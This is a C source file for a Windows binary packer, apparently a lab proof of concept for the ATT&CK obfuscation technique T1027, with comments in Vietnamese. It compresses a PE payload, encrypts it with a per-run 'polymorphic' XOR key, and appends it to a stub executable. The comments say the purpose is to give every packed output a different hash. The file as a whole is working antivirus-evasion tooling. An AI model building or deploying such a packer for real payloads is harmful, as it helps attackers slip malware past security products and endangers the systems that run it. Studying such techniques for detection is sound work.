/*
 * packer.c - Custom Binary Packer voi Polymorphic Key
 * S09 PoC - T1027
 *
 * Build:
 *   cl src\packer.c /Fe:bin\packer.exe /nologo /Od /link kernel32.lib ntdll.lib
 */

#pragma comment(lib, "kernel32.lib")
#pragma comment(lib, "ntdll.lib")

#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>

#define PACK_MAGIC   0x4B50594D
#define PACK_VERSION 0x03
#define KEY_SIZE     16

#pragma pack(push, 1)
typedef struct {
    uint32_t magic;
    uint8_t  version;
    uint8_t  key[KEY_SIZE];
    uint32_t orig_size;
    uint32_t comp_size;
    uint32_t enc_size;
    uint32_t crc32_orig;
    uint8_t  reserved[8];
} PACK_HEADER;
#pragma pack(pop)

typedef NTSTATUS (NTAPI *pfnRtlCompress)(
    USHORT, PUCHAR, ULONG, PUCHAR, ULONG, ULONG, PULONG, PVOID);
typedef NTSTATUS (NTAPI *pfnRtlGetWorkSpace)(
    USHORT, PULONG, PULONG);

/* ── CRC32 ── */
static uint32_t g_crc_tbl[256];
static void crc32_init(void) {
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c&1) ? (0xEDB88320u^(c>>1)) : (c>>1);
        g_crc_tbl[i] = c;
    }
}
static uint32_t crc32(const uint8_t *d, size_t n) {
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++)
        c = g_crc_tbl[(c^d[i])&0xFF]^(c>>8);
    return c^0xFFFFFFFFu;
}

/* ── POLYMORPHIC KEY GENERATION ──
   Moi lan chay sinh key khac nhau tu nhieu nguon entropy:
   - QueryPerformanceCounter (nanosecond precision)
   - System time
   - PID + TID
   - Stack ASLR address
   - Passphrase (optional salt)
   Ket qua: moi lan pack = key khac = output khac = hash khac
   ── */
static void generate_poly_key(const char *pass,
                               uint8_t out[KEY_SIZE]) {
    LARGE_INTEGER qpc;
    QueryPerformanceCounter(&qpc);

    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);

    DWORD pid = GetCurrentProcessId();
    DWORD tid = GetCurrentThreadId();

    /* Xay dung seed buffer tu nhieu nguon */
    uint8_t seed[64] = {0};
    size_t  off = 0;

    /* 1. QPC - thay doi tung nano giay */
    memcpy(seed+off, &qpc.QuadPart, 8); off += 8;

    /* 2. System time (100ns units) */
    uint64_t ft64 = ((uint64_t)ft.dwHighDateTime<<32)
                   | ft.dwLowDateTime;
    memcpy(seed+off, &ft64, 8); off += 8;

    /* 3. PID + TID */
    memcpy(seed+off, &pid, 4); off += 4;
    memcpy(seed+off, &tid, 4); off += 4;

    /* 4. Passphrase salt (up to 32 bytes) */
    size_t plen = strlen(pass);
    if (plen > 32) plen = 32;
    memcpy(seed+off, pass, plen); off += plen;

    /* 5. Stack address - ASLR randomness */
    uintptr_t sp = (uintptr_t)&seed;
    size_t spsz = sizeof(sp) < 8 ? sizeof(sp) : 8;
    memcpy(seed+off, &sp, spsz);

    /* FNV-1a cascade hash de sinh KEY_SIZE bytes */
    uint32_t h[4] = {
        0x811C9DC5u, 0xA3BE96B5u,
        0x2F3D5C7Eu, 0x91BF34A1u
    };
    for (size_t i = 0; i < 64; i++) {
        uint8_t b = seed[i];
        for (int j = 0; j < 4; j++) {
            h[j] ^= b;
            h[j] *= 0x01000193u;
            h[j] ^= (h[j] >> 13);
            h[j] += (h[(j+1)%4]<<3) | (h[(j+1)%4]>>29);
            h[j] ^= (h[(j+2)%4]>>7);
        }
    }
    memcpy(out, h, KEY_SIZE);
}

/* ── XOR ENCRYPT ── */
static void xor_crypt(uint8_t *data, size_t len,
                      const uint8_t *key, size_t klen) {
    for (size_t i = 0; i < len; i++) {
        uint8_t k     = key[i%klen];
        uint8_t shift = (uint8_t)(i%7);
        k = (uint8_t)((k<<shift)|(k>>(8-shift)));
        data[i] ^= k;
    }
}

/* ── ENTROPY ── */
static double calc_entropy(const uint8_t *data, size_t len) {
    if (!len) return 0.0;
    size_t freq[256] = {0};
    for (size_t i = 0; i < len; i++) freq[data[i]]++;
    double e = 0.0;
    for (int i = 0; i < 256; i++) {
        if (!freq[i]) continue;
        double p = (double)freq[i]/(double)len;
        double x = p; int ex = 0;
        while (x < 0.5)  { x *= 2.0; ex--; }
        while (x >= 1.0) { x /= 2.0; ex++; }
        double t = x - 0.7213;
        e -= p*((double)ex+(-0.5573+t*(2.2035+t*(-1.8711))));
    }
    return e;
}

/* ── FILE I/O ── */
static uint8_t *read_file(const char *path, size_t *sz) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h==INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open: %s\n", path); return NULL;
    }
    *sz = (size_t)GetFileSize(h, NULL);
    uint8_t *buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, *sz);
    DWORD rd = 0;
    ReadFile(h, buf, (DWORD)*sz, &rd, NULL);
    CloseHandle(h);
    return buf;
}

/* ════════════════════════════════════════
   MAIN
   ════════════════════════════════════════ */
int main(int argc, char *argv[]) {
    if (argc < 4) {
        printf("S09 Custom Packer v3 (Polymorphic)\n\n");
        printf("Usage  : packer.exe <payload> <stub> <output> [key]\n");
        printf("Example: packer.exe notepad.exe stub.exe out.exe MyKey\n");
        return 1;
    }

    const char *payload_path = argv[1];
    const char *stub_path    = argv[2];
    const char *output_path  = argv[3];
    const char *passphrase   = (argc>=5) ? argv[4] : "S09Key2024";

    crc32_init();

    printf("================================================\n");
    printf("  S09 Custom Packer v3 (Polymorphic) - T1027\n");
    printf("================================================\n");

    /* 1. Doc payload */
    size_t orig_size = 0;
    uint8_t *orig = read_file(payload_path, &orig_size);
    if (!orig) return 1;

    if (orig_size<2 || orig[0]!='M' || orig[1]!='Z') {
        printf("[-] Not a PE file!\n");
        HeapFree(GetProcessHeap(),0,orig); return 1;
    }

    uint32_t orig_crc = crc32(orig, orig_size);
    double   e_before = calc_entropy(orig, orig_size);
    printf("[1] Payload    : %s\n",   payload_path);
    printf("    Size       : %zu bytes\n", orig_size);
    printf("    CRC32      : 0x%08X\n",   orig_crc);
    printf("    Entropy    : %.4f bits/byte\n", e_before);

    /* 2. LZNT1 Compress */
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pfnRtlGetWorkSpace fnGetWS = (pfnRtlGetWorkSpace)
        GetProcAddress(hNtdll, "RtlGetCompressionWorkSpaceSize");
    pfnRtlCompress fnCompress  = (pfnRtlCompress)
        GetProcAddress(hNtdll, "RtlCompressBuffer");

    USHORT fmt = COMPRESSION_FORMAT_LZNT1|COMPRESSION_ENGINE_STANDARD;
    ULONG ws_size=0, frag_size=0;
    fnGetWS(fmt, &ws_size, &frag_size);
    void *workspace = HeapAlloc(GetProcessHeap(), 0, ws_size);

    size_t   comp_bound = orig_size*2+4096;
    uint8_t *comp_buf   = (uint8_t*)HeapAlloc(
        GetProcessHeap(), 0, comp_bound);
    ULONG comp_size = 0;

    NTSTATUS st = fnCompress(fmt,
        orig,(ULONG)orig_size,
        comp_buf,(ULONG)comp_bound,
        4096, &comp_size, workspace);
    HeapFree(GetProcessHeap(),0,workspace);

    if (st!=0) {
        printf("[-] Compress failed! 0x%08X\n",(unsigned)st);
        HeapFree(GetProcessHeap(),0,orig);
        HeapFree(GetProcessHeap(),0,comp_buf);
        return 1;
    }
    printf("[2] Compressed : %lu bytes (%.1f%% of original)\n",
           (unsigned long)comp_size,
           100.0*comp_size/orig_size);

    /* 3. POLYMORPHIC KEY + XOR encrypt */
    uint8_t key[KEY_SIZE];
    generate_poly_key(passphrase, key);

    printf("[3] Key (poly) : ");
    for (int i=0;i<KEY_SIZE;i++) printf("%02X",key[i]);
    printf("  <- unique moi lan pack!\n");

    xor_crypt(comp_buf, comp_size, key, KEY_SIZE);
    double e_after = calc_entropy(comp_buf, comp_size);
    printf("    Encrypted  : %lu bytes\n",(unsigned long)comp_size);
    printf("    Entropy    : %.4f %s\n",
           e_after, e_after>7.0?"<-- HIGH":"");

    /* 4. Build PACK_HEADER */
    PACK_HEADER hdr;
    memset(&hdr,0,sizeof(hdr));
    hdr.magic      = PACK_MAGIC;
    hdr.version    = PACK_VERSION;
    memcpy(hdr.key, key, KEY_SIZE);
    hdr.orig_size  = (uint32_t)orig_size;
    hdr.comp_size  = (uint32_t)comp_size;
    hdr.enc_size   = (uint32_t)comp_size;
    hdr.crc32_orig = orig_crc;

    /* 5. Doc stub */
    size_t stub_size = 0;
    uint8_t *stub = read_file(stub_path, &stub_size);

    /* 6. Ghi output */
    HANDLE hOut = CreateFileA(output_path, GENERIC_WRITE,
                              0, NULL, CREATE_ALWAYS, 0, NULL);
    if (hOut==INVALID_HANDLE_VALUE) {
        printf("[-] Cannot create output!\n"); return 1;
    }
    DWORD wr=0;
    if (stub && stub_size>0)
        WriteFile(hOut, stub, (DWORD)stub_size, &wr, NULL);
    WriteFile(hOut, &hdr, sizeof(hdr), &wr, NULL);
    WriteFile(hOut, comp_buf, (DWORD)comp_size, &wr, NULL);
    CloseHandle(hOut);

    size_t total = stub_size+sizeof(hdr)+comp_size;
    printf("[4] Output     : %s\n", output_path);
    printf("    Total size : %zu bytes\n", total);
    printf("\n[+] DONE!\n");
    printf("    Entropy BEFORE : %.4f\n", e_before);
    printf("    Entropy AFTER  : %.4f  (+%.4f)\n",
           e_after, e_after-e_before);
    printf("================================================\n");

    HeapFree(GetProcessHeap(),0,orig);
    HeapFree(GetProcessHeap(),0,comp_buf);
    if (stub) HeapFree(GetProcessHeap(),0,stub);
    return 0;
}